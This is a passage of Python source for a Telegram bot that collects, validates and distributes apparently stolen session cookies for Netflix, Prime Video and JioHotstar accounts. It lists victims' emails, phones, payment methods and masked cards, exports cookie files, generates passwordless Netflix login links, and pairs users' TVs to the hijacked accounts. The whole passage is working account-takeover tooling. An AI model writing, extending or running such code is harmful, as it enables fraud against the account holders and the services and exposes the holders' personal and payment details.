        rows.append([{"text": "🔑 Get NFToken (mobile login)", "callback_data": f"nft:{file_hash}"}])
    if is_privileged(user_id):
        export_cmd = {"amzn": "amzncookie", "nflx": "nfcookie", "jhs": "jhscookie"}.get(service, service)
        rows.append([{"text": f"📦 Export all {service} (/{export_cmd})", "callback_data": f"ex:{service}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": f"c:{service}:{country}"}])
    return {"inline_keyboard": rows}

def kb_primecheck():
    return {"inline_keyboard": [
        [{"text": "📂 Run on vault/cookie/amzn", "callback_data": "pc:amzn"}],
        [{"text": "📂 Run on hits/amzn", "callback_data": "pc:hits"}],
        [{"text": "⬅️ Back", "callback_data": "mn"}],
    ]}

def kb_back(target="mn"):
    return {"inline_keyboard": [[{"text": "⬅️ Back", "callback_data": target}]]}


# ===========================================================================
# Get Cookie handler
# ===========================================================================
def handle_get_cookie(chat_id, msg_id, service, file_hash, user_id, reply_to=None):
    path = _find_hit_file(service, file_hash)
    if not path:
        tg_edit(chat_id, msg_id, "❌ cookie file vanished\nrefresh via /browse",
                reply_markup=kb_back(f"b:{service}")); return
    if not path.exists():
        tg_edit(chat_id, msg_id, "❌ cookie file not found on disk",
                reply_markup=kb_back(f"b:{service}")); return
    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}[service]
    COOKIE_EXPORT_DIR.mkdir(parents=True, exist_ok=True)
    out_path = COOKIE_EXPORT_DIR / "output.txt"
    try: shutil.copy2(path, out_path)
    except Exception as e: tg_send(chat_id, f"❌ copy failed: {e}", reply_to=reply_to); return
    items = _meta_get(service)
    meta = None
    for it in items:
        if _acct_hash(it["file"]) == file_hash: meta = it; break
    caption_lines = [f"📄 {label} Cookie — output.txt", ""]
    if meta:
        caption_lines.append(f"👤 {meta.get('user','?')}")
        caption_lines.append(f"🌍 {meta.get('country','?')}")
        caption_lines.append(f"📦 {meta.get('plan','?')}")
        if meta.get("payment"): caption_lines.append(f"💳 {meta['payment']}")
    caption_lines.append(f"📄 source: {path.name}")
    caption = "\n".join(caption_lines)
    ack_id = tg_ack(chat_id, f"📄 sending {label} cookie as output.txt…", reply_to=reply_to)
    result = tg_send_document(chat_id, out_path, caption=caption, reply_to=reply_to, filename="output.txt")
    if result.get("ok"):
        STATS["single_cookie_exports"] += 1
        tg_edit(chat_id, ack_id, f"✅ {label} cookie sent as output.txt\n📄 source: {path.name}")
    else: tg_edit(chat_id, ack_id, f"❌ send failed: {result.get('error','?')}")
    try: out_path.unlink()
    except OSError: pass


# ===========================================================================
# Cookie export
# ===========================================================================
def _zip_hits_folder(service):
    files = _hits_files(service)
    if not files: return None
    EXPORT_DIR.mkdir(parents=True, exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    zip_path = EXPORT_DIR / f"{service}_hits_{ts}.zip"
    try:
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for f in files: zf.write(f, f"{service}/{f.name}")
        return zip_path
    except Exception as e:
        log.warning(f"zip_hits_folder {service}: {e}")
        try: zip_path.unlink()
        except OSError: pass
        return None

def handle_cookie_export(chat_id, service, user_id, reply_to=None):
    if not is_privileged(user_id):
        tg_send(chat_id, "🚫 not authorized — privileged only", reply_to=reply_to); return
    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}[service]
    count = {"amzn": amzn_hits_count, "nflx": nf_hits_count, "jhs": jhs_hits_count}[service]()
    if count == 0:
        tg_send(chat_id, f"📭 no working {label} cookies", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, f"📦 exporting {count} {label} cookie(s)…", reply_to=reply_to)
    zip_path = _zip_hits_folder(service)
    if not zip_path or not zip_path.exists():
        tg_edit(chat_id, ack_id, f"❌ zip failed for {service}"); return
    try: size_kb = zip_path.stat().st_size // 1024
    except Exception: size_kb = 0
    caption = (f"📦 {label} cookie export\n📁 {count} file(s)\n🗜️ {size_kb} KB\n"
               f"📅 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    result = tg_send_document(chat_id, zip_path, caption=caption, reply_to=reply_to)
    if result.get("ok"):
        STATS["cookie_exports"] += 1
        tg_edit(chat_id, ack_id, f"✅ {label} export sent\n📁 {count} file(s) · 🗜️ {size_kb} KB")
    else: tg_edit(chat_id, ack_id, f"❌ send failed: {result.get('error', '?')}")
    try: zip_path.unlink()
    except OSError: pass


# ===========================================================================
# v7.8: /nftoken — picks from Netflix Cookies Hit/ folder
# ===========================================================================
def handle_nftoken(chat_id, reply_to=None):
    STATS["nftoken_gens"] += 1
    # v8.1: collect from Netflix Cookies Hit/ and plan subdirs — SKIP Free plan completely
    all_files = []
    # check flat folder
    if HITS_NFLX.exists():
        for f in HITS_NFLX.iterdir():
            if f.is_file() and f.suffix.lower() in (".txt", ".json"):
                all_files.append(f)
    # check plan subdirs (Free excluded since v8.1)
    for plan_key, plan_dir in NFLX_PLAN_DIRS.items():
        # v8.1: skip Free plan completely (Free plan removed from vault)
        if plan_key == "free": continue
        if plan_dir.exists():
            for f in plan_dir.iterdir():
                if f.is_file() and f.suffix.lower() in (".txt", ".json"):
                    all_files.append(f)
    # v8.1: also skip the legacy 'Netflix Cookies Hit/Free/' folder if it still exists
    # (already filtered out by the plan_key check above since 'free' was removed from NFLX_PLAN_DIRS)
    if not all_files:
        tg_send(chat_id, "😔 no nflx cookies in Netflix Cookies Hit/ (paid plans only)\nupload some and run /check",
                reply_to=reply_to); return
    ack_id = tg_ack(chat_id, "🔑 generating NFToken from a random nflx hit cookie…", reply_to=reply_to)
    random.shuffle(all_files)
    winner = None
    for f in all_files[:5]:
        try:
            raw = f.read_text(encoding="utf-8", errors="ignore")
            ck = nf_extract_dict(raw)
            if not ck: continue
            # v8.1: verify this cookie is a paid account before generating token
            # (skip Free plan accounts entirely so /nftoken never returns Free)
            info = nf_check_account(ck, timeout=6)
            if info and info.get("plan_key") == "free":
                continue
            tok_data = nf_get_nftoken(ck, timeout=8)
            if tok_data and tok_data.get("token"):
                winner = (f, ck, tok_data, info); break
        except Exception: continue
    if not winner:
        STATS["nftoken_fail"] += 1
        tg_edit(chat_id, ack_id, "❌ no NFToken could be generated\ntry /check to refresh, then /nftoken again\n(Free plan accounts are skipped)")
        return
    f, ck, tok_data, info = winner
    token = tok_data["token"]
    STATS["nftoken_ok"] += 1
    mobile_link = f"https://netflix.com/unsupported?nftoken={token}"
    country = (info or {}).get("country", "?"); plan = (info or {}).get("plan", "?")
    email = (info or {}).get("email") or (info or {}).get("name") or "unknown"
    expires = tok_data.get("expires")
    lines = ["🔑 Netflix NFToken — Mobile Login", "",
             f"👤 Account: {email}", f"🌍 Country: {country}", f"📦 Plan: {plan}",
             f"📄 cookie: {f.name}", "", "📱 Mobile Login Link:", mobile_link]
    if expires: lines.append(f"\n⏳ Token expires: {expires}")
    lines.append("\nOpen the link on a phone/browser to log in without password.")
    tg_edit(chat_id, ack_id, "\n".join(lines))


# ===========================================================================
# /nfcheck handler
# ===========================================================================
def handle_nfcheck_cmd(chat_id, args, user_id, reply_to=None, edit_msg_id=None):
    if not is_privileged(user_id):
        tg_send(chat_id, "🚫 not authorized", reply_to=reply_to); return
    folder = "vault/cookie/nflx"; threads = 5
    if args:
        if args[0].lower() in ("nflx", "vault", "v"): folder = "vault/cookie/nflx"
        elif args[0].lower() in ("hits", "h"): folder = "Netflix Cookies Hit"
        else: folder = args[0]
        if len(args) > 1 and args[1].isdigit(): threads = max(1, min(50, int(args[1])))
    if not Path(folder).exists():
        msg = f"❌ folder not found: {folder}"
        if edit_msg_id: tg_edit(chat_id, edit_msg_id, msg, reply_markup=kb_back("mn"))
        else: tg_send(chat_id, msg, reply_to=reply_to)
        return
    if edit_msg_id:
        tg_edit(chat_id, edit_msg_id, f"🎬 running nf_checker.py on {folder} ({threads} threads)…")
        msg_id = edit_msg_id
    else:
        msg_id = tg_ack(chat_id, f"🎬 running nf_checker.py on {folder} ({threads} threads)…", reply_to=reply_to)
    result = run_nf_checker(folder, threads)
    if not result.get("ok"):
        body = f"❌ nf check failed\nerror: {result.get('error','?')}"
        if result.get("stderr"): body += f"\nstderr: {result['stderr']}"
        tg_edit(chat_id, msg_id, body, reply_markup=kb_back("mn")); return
    lines = ["🎬 NF Checker Complete", "",
             f"📁 folder: {folder}", f"🧵 threads: {threads}",
             f"📊 total: {result.get('total',0)} | hits: {result.get('hits',0)} | bad: {result.get('bad',0)} | errors: {result.get('errors',0)}",
             f"📂 hits saved to: hits/ (by nf_checker.py)", "",
             "── stdout (tail) ──", result.get("stdout", "")[-1500:]]
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_back("mn"))


# ===========================================================================
# UI: menus + browse + details
# ===========================================================================
def show_main_menu(chat_id, msg_id, user_id):
    priv = is_privileged(user_id)
    a_n = len(_meta_get("amzn")); n_n = len(_meta_get("nflx")); j_n = len(_meta_get("jhs"))
    text = (f"🏠 Main Menu\n\n👤 {user_display(user_id)}\n"
            f"🔒 {'privileged ✓' if priv else 'guest'}\n\n"
            f"📦 working accounts\n"
            f"  📺 PrimeVideo: {a_n} (Prime Cookies Hit/)\n"
            f"  🎬 Netflix:   {n_n} (Netflix Cookies Hit/)\n"
            f"  🔥 JioHotstar: {j_n}\n\n"
            f"🌐 JHS proxies: {_jhs_proxy_count()} (age {_jhs_proxies_age()})\n"
            f"⚙️ workers: {CHECK_WORKERS} (auto-adopted)\n\nPick an option:")
    tg_edit(chat_id, msg_id, text, reply_markup=kb_main(user_id))

def show_help(chat_id, msg_id):
    text = ("❓ Help\n\n🎬 Dual Vault Bot v8.1\n"
            "📺 PrimeVideo + 🎬 Netflix + 🔥 JioHotstar\n"
            "Prime Cookies Hit/ = PrimeVideo working cookies\n"
            "Netflix Cookies Hit/ = Netflix working cookies (by plan, Free removed)\n\n"
            "📋 commands\n/start /menu /browse\n"
            "/amzn <6-char> — activate PrimeVideo\n"
            "/tv <8-digit> — activate Netflix\n"
            "/jhs — JioHotstar QR login\n"
            "/nftoken — Netflix mobile login link\n"
            "/nfcheck — run nf_checker.py (privileged)\n"
            "/nfcookie /amzncookie /jhscookie — export (privileged)\n"
            "/jhsrefresh /jhsproxy (privileged)\n"
            "/primecheck /check /health /files /stats (privileged)\n\n"
            "📤 .zip/.rar/.txt/.json → auto-extract + Netscape convert\n"
            "🔗 Browse → account → Get Cookie → output.txt\n"
            "🔑 Browse → NF account → Get NFToken (mobile login)")
    tg_edit(chat_id, msg_id, text, reply_markup=kb_back("mn"))

def show_browse(chat_id, msg_id, user_id):
    a_n = len(_meta_get("amzn")); n_n = len(_meta_get("nflx")); j_n = len(_meta_get("jhs"))
    a_age = _cache_age("amzn") or "empty"; n_age = _cache_age("nflx") or "empty"; j_age = _cache_age("jhs") or "empty"
    text = ("🔍 Browse Hits\n\n"
            f"📺 PrimeVideo: {a_n} working ({a_age}) — Prime Cookies Hit/\n"
            f"🎬 Netflix: {n_n} working ({n_age}) — Netflix Cookies Hit/\n"
            f"🔥 JioHotstar: {j_n} working ({j_age})\n\n"
            "📺 PrimeVideo / 🎬 Netflix / 🔥 JioHotstar → browse by country")
    tg_edit(chat_id, msg_id, text, reply_markup=kb_browse())

def show_nf_plans(chat_id, msg_id):
    items = [x for x in _meta_get("nflx") if x.get("plan_key") != "free"]  # v8.0: hide Free plan accounts
    if not items:
        tg_edit(chat_id, msg_id, "📭 no working Netflix accounts in Netflix Cookies Hit/ (paid plans only)",
                reply_markup=kb_back("br")); return
    text = f"🎬 Netflix — {len(items)} working (paid)\nBrowse by plan:\n\nTap a plan:"
    tg_edit(chat_id, msg_id, text, reply_markup=kb_nf_plans())

def show_accounts_by_plan(chat_id, msg_id, plan_key, page=0):
    items = _meta_get_by_plan(plan_key)
    label = NFLX_PLAN_LABELS.get(plan_key, plan_key)
    if not items:
        tg_edit(chat_id, msg_id, f"📭 no Netflix {label} accounts",
                reply_markup=kb_back("b:nflx")); return
    total_pages = (len(items) + ACCOUNTS_PER_PAGE - 1) // ACCOUNTS_PER_PAGE
    text = f"📦 {label} — {len(items)} account(s)\n📄 Page {page+1}/{total_pages}\n\nPick one:"
    tg_edit(chat_id, msg_id, text, reply_markup=kb_accounts_paged_plan(plan_key, items, page))

def show_countries(chat_id, msg_id, service):
    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}.get(service, service)
    items = _meta_get(service)
    if not items:
        tg_edit(chat_id, msg_id, f"📭 no working {label} accounts",
                reply_markup=kb_back("br")); return
    countries = {}
    for it in items:
        cc = (it.get("country") or "??").upper(); countries[cc] = countries.get(cc, 0) + 1
    text = f"🌍 {label} — {len(items)} working across {len(countries)} countries\n\nPick a country:"
    tg_edit(chat_id, msg_id, text, reply_markup=kb_countries(service, countries))

def show_accounts(chat_id, msg_id, service, country, page=0):
    items = _meta_get(service)
    in_cc = [i for i in items if (i.get("country") or "??").upper() == country.upper()]
    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}.get(service, service)
    if not in_cc:
        tg_edit(chat_id, msg_id, f"📭 no {label} accounts in {country}",
                reply_markup=kb_back(f"b:{service}")); return
    total_pages = (len(in_cc) + ACCOUNTS_PER_PAGE - 1) // ACCOUNTS_PER_PAGE
    text = f"🌍 {country} — {label}\n{len(in_cc)} working account(s)\n📄 Page {page+1}/{total_pages}\n\nPick one:"
    tg_edit(chat_id, msg_id, text, reply_markup=kb_accounts_paged(service, country, in_cc, page))

def show_account_detail(chat_id, msg_id, service, h, user_id):
    items = _meta_get(service)
    match = None
    for it in items:
        if _acct_hash(it["file"]) == h: match = it; break
    if not match:
        tg_edit(chat_id, msg_id, "❌ account not found\nrefresh via /browse",
                reply_markup=kb_back(f"b:{service}")); return
    label = {"amzn": "PrimeVideo", "nflx": "Netflix", "jhs": "JioHotstar"}.get(service, service)
    country = (match.get("country") or "??").upper()
    lines = [f"📋 Account Detail — {label}", "", f"🌍 Country : {country}",
             f"👤 User    : {match.get('user') or 'unknown'}", f"📦 Plan    : {match.get('plan') or '?'}"]
    for k, emoji, field in [("payment","💳","Payment"),("masked_card","   ","Card"),
            ("plan_price","💰","Price"),("video_quality","🎞️","Quality"),
            ("max_streams","📺","Streams"),("member_since","📅","Member"),
            ("next_billing","🗓️","Next"),("profiles","👥","Profiles"),
            ("hold_status","⏸️","Hold"),("email_verified","✅","Email"),
            ("expiry","⏳","Expires"),("days_left","   ","Days left"),
            ("show_ads","📢","Ads"),("phone","📞","Phone")]:
        v = match.get(k)
        if v: lines.append(f"{emoji} {field}: {v}")
    lines.append(f"\n📄 {match.get('file','?')}")
    lines.append("\n📄 Get Cookie → sends output.txt")
    if service != "jhs": lines.append("🔗 Activate on TV → send code in chat")
    if service == "nflx": lines.append("🔑 Get NFToken → mobile login link (v8.1)")
    tg_edit(chat_id, msg_id, "\n".join(lines), reply_markup=kb_account_detail(service, country, h, user_id))

def show_primecheck_menu(chat_id, msg_id):
    if not PRIME_CHECKER_SCRIPT.exists():
        tg_edit(chat_id, msg_id, f"❌ prime_checker.py not found", reply_markup=kb_back("mn")); return
    tg_edit(chat_id, msg_id, "🎬 Prime Checker\n\nPick a source folder:", reply_markup=kb_primecheck())


# ===========================================================================
# Upload pipeline
# ===========================================================================
def _quick_amazon_save(raw, path):
    norm = convert_to_pure_netscape(raw, domain=".amazon.com")
    jar = parse_netscape_cookies(norm)
    if not jar or not has_session(jar): return None
    dest = _unique_path(VAULT_DIR, path.stem, ".txt")
    try: dest.write_text(norm, encoding="utf-8")
    except Exception as e: return {"line": f"✗ {path.name}: amzn save ({e})", "hit": False}
    return {"line": f"✓ {path.name}: amzn ({len(jar)} ck) → staging {dest.name} [Netscape]", "hit": True}

def _analyze_netflix_upload(raw, path):
    ck = nf_extract_dict(raw)
    if not ck: return None
    netscape_raw = convert_to_pure_netscape(raw, domain=".netflix.com")
    info = nf_check_account(ck, timeout=TIMEOUT_VALID)
    dest = _unique_path(NFLX_DIR, path.stem, ".txt")
    try: dest.write_text(netscape_raw, encoding="utf-8")
    except Exception as e: return {"line": f"✗ {path.name}: nflx save ({e})", "hit": False}
    if not info: return {"line": f"→ {path.name}: nflx staged {dest.name} [Netscape]", "hit": False}
    if info.get("is_subscribed") or info.get("has_token"):
        return {"line": f"✓ {path.name}: nflx {info.get('country','??')} {info.get('plan','paid')} → staging [Netscape]", "hit": True}
    return {"line": f"→ {path.name}: nflx staged [Netscape] (no paid sub)", "hit": False}

def _analyze_jhs_upload(raw, path):
    ck = jhs_extract_dict(raw)
    if not ck: return None
    netscape_raw = convert_to_pure_netscape(raw, domain=".hotstar.com")
    dest = _unique_path(JHS_DIR, path.stem, ".txt")
    try: dest.write_text(netscape_raw, encoding="utf-8")
    except Exception as e: return {"line": f"✗ {path.name}: jhs save ({e})", "hit": False}
    return {"line": f"✓ {path.name}: jhs staged {dest.name} [Netscape]", "hit": True}

def _analyze_file(path):
    try: raw = path.read_text(encoding="utf-8", errors="replace")
    except Exception as e: return {"line": f"✗ {path.name}: read ({e})", "hit": False}
    r = _analyze_jhs_upload(raw, path)
    if r: return r
    r = _analyze_netflix_upload(raw, path)
    if r: return r
    r = _quick_amazon_save(raw, path)
    if r: return r
    return {"line": f"✗ {path.name}: unrecognized", "hit": False}

def _analyze_parallel(files):
    results = {}
    if not files: return results
    workers = min(16, max(1, len(files)))
    pool = ThreadPoolExecutor(max_workers=workers)
    fs = {pool.submit(_analyze_file, f): f for f in files}
    timed_out = 0
    try:
        for fut in as_completed(fs, timeout=UPLOAD_ANALYZE_TIMEOUT):
            f = fs[fut]
            try: results[f.name] = fut.result()
            except Exception as e: results[f.name] = {"line": f"✗ {f.name}: {e}", "hit": False}
    except TimeoutError:
        STATS["upload_timeouts"] += 1
        for fut, f in fs.items():
            if not fut.done():
                fut.cancel()
                if f.name not in results:
                    results[f.name] = {"line": f"⏱ {f.name}: skipped (timeout)", "hit": False}
                    timed_out += 1
    finally: pool.shutdown(wait=False, cancel_futures=True)
    if timed_out:
        results["_timeout_note"] = {"line": f"⚠ {timed_out} file(s) skipped (timeout)", "hit": False}
    return results

def _safe_extract_zip(zip_path, dest):
    MAX_FILES, MAX_FILE, MAX_TOTAL = 500, 20*1024*1024, 100*1024*1024
    files = 0; total = 0; root = dest.resolve()
    with zipfile.ZipFile(zip_path) as zf:
        for info in zf.infolist():
            if info.is_dir() or files >= MAX_FILES: continue
            if info.file_size > MAX_FILE or total + info.file_size > MAX_TOTAL: continue
            parts = [p for p in info.filename.replace("\\", "/").split("/") if p and p not in (".", "..")]
            if not parts: continue
            target = root
            for p in parts: target = target / p
            try: target = target.resolve()
            except Exception: continue
            if not str(target).startswith(str(root) + os.sep): continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(info) as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst, length=2_097_152)
            files += 1; total += info.file_size
    return files, total

def _find_rar_tool():
    """v8.0: find a usable unrar/bsdtar/7z binary for rarfile lib. Returns path or ''."""
    for name in ("unrar", "unar", "bsdtar", "7z", "7za", "7zr"):
        try:
            path = shutil.which(name)
            if path: return path
        except Exception: pass
    return ""


def _safe_extract_rar(rar_path, dest):
    """v8.0: rar extraction with subprocess fallback for 'Cannot find working tool' error.
    1) Try rarfile lib (prefers unrar/unar/bsdtar/7z).
    2) If rarfile fails with tool-related error, fall back to direct subprocess calls.
    """
    MAX_FILES, MAX_FILE, MAX_TOTAL = 500, 20*1024*1024, 100*1024*1024
    # --- attempt 1: rarfile lib (with tool hint) ---
    if _HAS_RARFILE:
        # v8.0: prime rarfile's UNRAR_TOOL if found
        tool = _find_rar_tool()
        if tool:
            try:
                rarfile.UNRAR_TOOL = tool  # type: ignore[attr-defined]
            except Exception:
                pass
        try:
            files = 0; total = 0; root = dest.resolve()
            with rarfile.RarFile(str(rar_path)) as rf:
                for info in rf.infolist():
                    if info.is_dir() or files >= MAX_FILES: continue
                    if info.file_size > MAX_FILE or total + info.file_size > MAX_TOTAL: continue
                    parts = [p for p in info.filename.replace("\\", "/").split("/") if p and p not in (".", "..")]
                    if not parts: continue
                    target = root
                    for p in parts: target = target / p
                    try: target = target.resolve()
                    except Exception: continue
                    if not str(target).startswith(str(root) + os.sep): continue
                    target.parent.mkdir(parents=True, exist_ok=True)
                    with rf.open(info) as src, open(target, "wb") as dst:
                        shutil.copyfileobj(src, dst, length=2_097_152)
                    files += 1; total += info.file_size
            return files, total
        except Exception as e:
            err = str(e).lower()
            log.warning(f"rarfile lib failed ({e}); trying subprocess fallback")
            # only fall through if it's a tool/decoder problem
            if "cannot find" not in err and "no working" not in err and "tool" not in err \
               and "rarfile" not in err and "unrar" not in err and "decode" not in err:
                raise
    # --- attempt 2: subprocess fallback ---
    root = dest.resolve()
    root.mkdir(parents=True, exist_ok=True)
    tools = [
        ("unrar",  ["x", "-y", "-o+", str(rar_path), str(dest) + "/"]),
        ("unar",   ["-f", "-o", str(dest), str(rar_path)]),
        ("bsdtar", ["-xf", str(rar_path), "-C", str(dest)]),
        ("7z",     ["x", str(rar_path), f"-o{dest}", "-y"]),
        ("7za",    ["x", str(rar_path), f"-o{dest}", "-y"]),
    ]
    last_err = "no rar tool installed (unrar/unar/bsdtar/7z)"
    for bin_name, args in tools:
        try:
            bin_path = shutil.which(bin_name)
            if not bin_path: continue
            proc = subprocess.run([bin_path] + args, capture_output=True, text=True, timeout=300)
            if proc.returncode == 0:
                files = 0; total = 0
                for f in root.rglob("*"):
                    if f.is_file():
                        sz = f.stat().st_size
                        if sz > MAX_FILE: f.unlink(); continue
                        if total + sz > MAX_TOTAL: f.unlink(); continue
                        files += 1; total += sz
                        if files >= MAX_FILES: break
                return files, total
            last_err = f"{bin_name} rc={proc.returncode}: {(proc.stderr or '')[:120]}"
            log.warning(f"rar subprocess {bin_name}: {last_err}")
        except Exception as e:
            last_err = f"{bin_name}: {e}"
            log.warning(f"rar subprocess {bin_name} exc: {e}")
            continue
    raise RuntimeError(f"extract: cannot find working tool ({last_err})")

def _process_archive(archive_path):
    lines = [f"📦 {archive_path.name}"]
    edir = UPLOAD_DIR / f"_x_{int(time.time())}"
    edir.mkdir(parents=True, exist_ok=True)
    ext = archive_path.suffix.lower()
    try:
        if ext == ".zip": files, total = _safe_extract_zip(archive_path, edir)
        elif ext == ".rar":
            # v8.0: try rarfile + subprocess fallback (unrar/bsdtar/7z). Works even without rarfile.
            files, total = _safe_extract_rar(archive_path, edir)
        else:
            shutil.rmtree(edir, ignore_errors=True)
            return f"❌ unsupported archive: {ext}"
    except Exception as e:
        shutil.rmtree(edir, ignore_errors=True)
        return f"❌ extract failed: {e}"
    lines.append(f"  extracted: {files} file(s), {total//1024} KB")
    cands = [f for f in edir.rglob("*") if f.is_file() and f.suffix.lower() in (".txt", ".json")]
    if not cands:
        shutil.rmtree(edir, ignore_errors=True)
        return "\n".join(lines + ["  no .txt/.json inside"])
    lines.append(f"  routing {len(cands)} cookie(s) to staging (parallel)…\n")
    results = _analyze_parallel(cands)
    staged = sum(1 for r in results.values() if isinstance(r, dict) and r.get("hit"))
    for f in cands:
        r = results.get(f.name, {})
        if isinstance(r, dict): lines.append(r.get("line", f"✗ {f.name}"))
    if "_timeout_note" in results: lines.append(""); lines.append(results["_timeout_note"]["line"])
    shutil.rmtree(edir, ignore_errors=True)
    lines.append(f"\nstaging: +{staged} file(s) queued [Netscape converted]")
    return "\n".join(lines)

def _process_upload(path):
    ext = path.suffix.lower()
    if ext in (".zip", ".rar"): return _process_archive(path)
    r = _analyze_file(path)
    return f"📄 {path.name}\n{r['line']}"


# ===========================================================================
# Text-command handlers
# ===========================================================================
def handle_document(chat_id, doc, reply_to=None):
    file_id = doc.get("file_id"); name = doc.get("file_name") or "upload.bin"
    size = doc.get("file_size", 0)
    if not file_id: tg_send(chat_id, "❌ no file_id", reply_to=reply_to); return
    ext = Path(name).suffix.lower()
    if ext not in (".zip", ".rar", ".txt", ".json"):
        tg_send(chat_id, f"❌ only .zip/.rar/.txt/.json (got {ext or '?'})", reply_to=reply_to); return
    if size > 20 * 1024 * 1024:
        tg_send(chat_id, f"❌ too large: {size//1024//1024} MB (max 20)", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, f"📥 receiving {name} ({max(1, size//1024)} KB)…", reply_to=reply_to)
    info = tg("getFile", file_id=file_id, timeout=8)
    if not info.get("ok"):
        tg_edit(chat_id, ack_id, f"❌ getFile: {info.get('description', info)}"); return
    remote = info["result"]["file_path"]
    UPLOAD_DIR.mkdir(parents=True, exist_ok=True)
    dest = UPLOAD_DIR / sanitize(name)
    t1 = time.time()
    try:
        written = _stream_to_file(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{remote}", dest, timeout=90)
    except Exception as e:
        tg_edit(chat_id, ack_id, f"❌ download: {e}"); return
    dt = time.time() - t1
    speed = (written / 1024) / dt if dt > 0 else 0
    tg_edit(chat_id, ack_id, f"📦 got {written//1024} KB in {dt:.1f}s ({speed:.0f} KB/s)\nrouting to staging…")
    try: report = _process_upload(dest)
    except TimeoutError as e:
        STATS["upload_timeouts"] += 1
        report = f"⚠ {name}: timed out (network slow)\nfile staged — promote loop will validate"
    except Exception as e:
        log.exception("upload"); report = f"❌ analysis: {e}"
    tg_edit(chat_id, ack_id, report)

def handle_amzn(chat_id, args, reply_to=None):
    if args and args[0].upper() == "TV": args = args[1:]
    if not args:
        tg_send(chat_id, "Usage: /amzn <6-char-code>   (or /amzn TV <code>)", reply_to=reply_to); return
    code = re.sub(r"[^A-Za-z0-9]", "", args[0]).upper()
    if len(code) != 6:
        tg_send(chat_id, "❌ code must be 6 alphanumeric", reply_to=reply_to); return
    files = _hits_files("amzn")
    if not files:
        tg_send(chat_id, "❌ no working amzn cookies in Prime Cookies Hit/", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, f"🔎 searching {min(len(files), 40)} hit cookie(s) for {code}…", reply_to=reply_to)
    random.shuffle(files); files = files[:40]
    winner = None
    pool = ThreadPoolExecutor(max_workers=min(20, len(files)))
    try:
        futs = {}
        for f in files:
            try:
                jar, raw = load_cookie_file(str(f))
                if has_session(jar): futs[pool.submit(validate_session, jar)] = (f, jar, raw)
            except Exception: pass
        if not futs:
            tg_edit(chat_id, ack_id, "❌ no valid amzn cookies in Prime Cookies Hit/"); return
        seen = set()
        while futs and not winner:
            done, _ = wait(list(futs.keys()), timeout=15, return_when=FIRST_COMPLETED)
            if not done: break
            for fut in done:
                trio = futs.pop(fut, None)
                if not trio or trio[0] in seen: continue
                seen.add(trio[0])
                try: chk = fut.result()
                except Exception: continue
                if chk.get("valid"): winner = trio; break
    finally:
        for p in list(futs.keys()): p.cancel()
        pool.shutdown(wait=False)
    if not winner:
        tg_edit(chat_id, ack_id, "❌ no valid amzn cookie in Prime Cookies Hit/"); return
    path, jar, raw = winner
    det = fetch_subscription_details(jar)
    res = pair_smart_tv(jar, code)
    if res.get("success"):
        tg_edit(chat_id, ack_id, f"✅ TV ACTIVATED\ncookie: {path.name}\ncountry: {det.get('country','?')}\nplan: {det.get('plan','?')}")
    else:
        tg_edit(chat_id, ack_id, f"❌ activation failed\ncode: {code}\nerror: {res.get('error','?')}")

def handle_tv(chat_id, args, reply_to=None):
    if not args:
        tg_send(chat_id, "❌ Usage: /tv 12345678", reply_to=reply_to); return
    tv_code = re.sub(r"\D", "", args[0])
    if len(tv_code) != 8:
        tg_send(chat_id, "❌ code must be 8 digits", reply_to=reply_to); return
    if nf_hits_count() == 0:
        tg_send(chat_id, "😔 no working nflx cookies in Netflix Cookies Hit/", reply_to=reply_to); return
    ack_id = tg_ack(chat_id, f"🔎 Netflix TV — code {tv_code}\nsearching hits/…", reply_to=reply_to)
    result = nf_process_login(tv_code)
    if result.get("success"):
        STATS["logins"] += 1; STATS["ok"] += 1
        extra = f"\n📋 {result['note']}" if result.get("note") else ""
        text = f"✅ TV ACTIVATED\ncode: {tv_code}\ncountry: {result.get('country','?')}\nplan: {result.get('plan','?')}{extra}"
    elif result.get("error") == "no_cookies":
        STATS["logins"] += 1; STATS["fail"] += 1; text = "😔 hits/ empty"
    elif result.get("error") == "all_dead":
        STATS["logins"] += 1; STATS["fail"] += 1; text = "❌ no working netflix account"
    elif result.get("error") == "Invalid or expired TV code":
        STATS["logins"] += 1; STATS["bad_code"] += 1
        text = f"❌ code invalid/expired\ncode: {tv_code}"
    else:
        STATS["logins"] += 1; STATS["bad_code"] += 1
        text = f"❌ failed\ncode: {tv_code}\nerror: {result.get('error','?')}"
    tg_edit(chat_id, ack_id, text)

def nf_process_login(code):
    files = _hits_files("nflx")
    if not files: return {"success": False, "error": "no_cookies"}
    random.shuffle(files); files = files[:40]
    pool = ThreadPoolExecutor(max_workers=min(20, len(files)))
    futures = {}
    try:
        for f in files: futures[pool.submit(_nf_load_and_validate, f)] = f
        winner = None; seen = set()
        while futures:
            done, _ = wait(list(futures.keys()), timeout=15, return_when=FIRST_COMPLETED)
            if not done: break
            for fut in done:
                f = futures.pop(fut, None)
                if not f or f in seen: continue
                seen.add(f)
                try: info = fut.result()
                except Exception: info = None
                if info: winner = (f, info); break
            if winner: break
        if not winner: return {"success": False, "error": "all_dead"}
        f, info = winner
        session = Session(info["_cookies"])
        res = nf_activate_tv2(session, code)
        res["country"] = info.get("country", "?")
        res["plan"] = info.get("plan") or ("paid" if info.get("has_token") else "unknown")
        return res
    finally:
        for p in list(futures.keys()): p.cancel()
        pool.shutdown(wait=False)

def handle_activate_request(chat_id, msg_id, service, file_hash):
    path = _find_hit_file(service, file_hash)
    if not path:
        tg_edit(chat_id, msg_id, "❌ cookie file vanished\nrefresh via /browse",
                reply_markup=kb_back(f"b:{service}")); return
    _pending_set(chat_id, service, file_hash)
